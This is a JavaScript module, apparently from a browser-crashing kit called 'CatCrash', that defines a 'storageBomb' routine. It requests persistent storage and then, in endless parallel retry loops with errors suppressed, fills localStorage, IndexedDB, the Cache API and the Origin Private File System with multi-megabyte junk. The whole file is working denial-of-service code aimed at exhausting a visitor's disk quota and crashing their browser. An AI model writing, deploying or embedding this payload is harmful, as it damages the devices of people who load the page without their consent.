(function () {
    'use strict';

    const CC = window.CatCrash = window.CatCrash || {};

    function localStorageFlood() {
        const junk = new Array(65536).fill('comedymoon').join('');
        let pad = 0;
        const loop = function () {
            try {
                for (let i = 0; i < 8; i++) {
                    localStorage.setItem('cc-' + Date.now() + '-' + Math.random(), junk + (pad++));
                }
            } catch (e) {}
            setTimeout(loop, 50);
        };
        loop();
    }

    function idbFlood() {
        if (!window.indexedDB) return;
        let open;
        try {
            open = indexedDB.open('catcrash', 1);
        } catch (e) {
            return;
        }
        open.onupgradeneeded = function () {
            try {
                if (!open.result.objectStoreNames.contains('b')) open.result.createObjectStore('b');
            } catch (e) {}
        };
        open.onerror = function () {};
        open.onsuccess = function () {
            const db = open.result;
            const block = new Uint8Array(16 * 1024 * 1024);
            for (let i = 0; i < block.length; i += 4096) block[i] = i & 255;
            let n = 0;
            const write = function () {
                try {
                    const tx = db.transaction('b', 'readwrite');
                    tx.objectStore('b').put(block, 'k' + (n++) + '-' + Math.random());
                    tx.oncomplete = function () { setTimeout(write, 0); };
                    tx.onerror = function () { setTimeout(write, 25); };
                    tx.onabort = function () { setTimeout(write, 25); };
                } catch (e) {
                    setTimeout(write, 50);
                }
            };
            write();
        };
    }

    function cacheFlood() {
        if (!window.caches) return;
        const body = new Uint8Array(32 * 1024 * 1024);

        const writer = function () {
            const open = function () {
                caches.open('catcrash-fill').then(function (cache) {
                    let n = 0;
                    const put = function () {
                        const res = new Response(body, {
                            headers: { 'content-type': 'application/octet-stream' }
                        });
                        cache.put('/cc/' + Math.random() + '/' + (n++), res).then(
                            function () { setTimeout(put, 0); },
                            function () { setTimeout(put, 40); }
                        );
                    };
                    put();
                }).catch(function () { setTimeout(open, 100); });
            };
            open();
        };

        for (let i = 0; i < 4; i++) writer();
    }

    function opfsFlood() {
        if (!navigator.storage || !navigator.storage.getDirectory) return;
        const chunk = new Uint8Array(64 * 1024 * 1024);

        const writer = function () {
            navigator.storage.getDirectory().then(function (root) {
                let n = 0;
                const write = function () {
                    const name = 'cc-' + (n++) + '-' + Math.random();
                    root.getFileHandle(name, { create: true }).then(function (fh) {
                        return fh.createWritable().then(function (w) {
                            return w.write(chunk).then(function () { return w.close(); });
                        });
                    }).then(
                        function () { setTimeout(write, 0); },
                        function () { setTimeout(write, 80); }
                    );
                };
                write();
            }).catch(function () { setTimeout(writer, 200); });
        };

        for (let i = 0; i < 4; i++) writer();
    }

    CC.storageBomb = function () {
        CC.try(function () {
            if (navigator.storage && navigator.storage.persist) {
                navigator.storage.persist().catch(function () {});
            }
        });
        CC.try(localStorageFlood);
        CC.try(idbFlood);
        CC.try(cacheFlood);
        CC.try(opfsFlood);
    };
})();
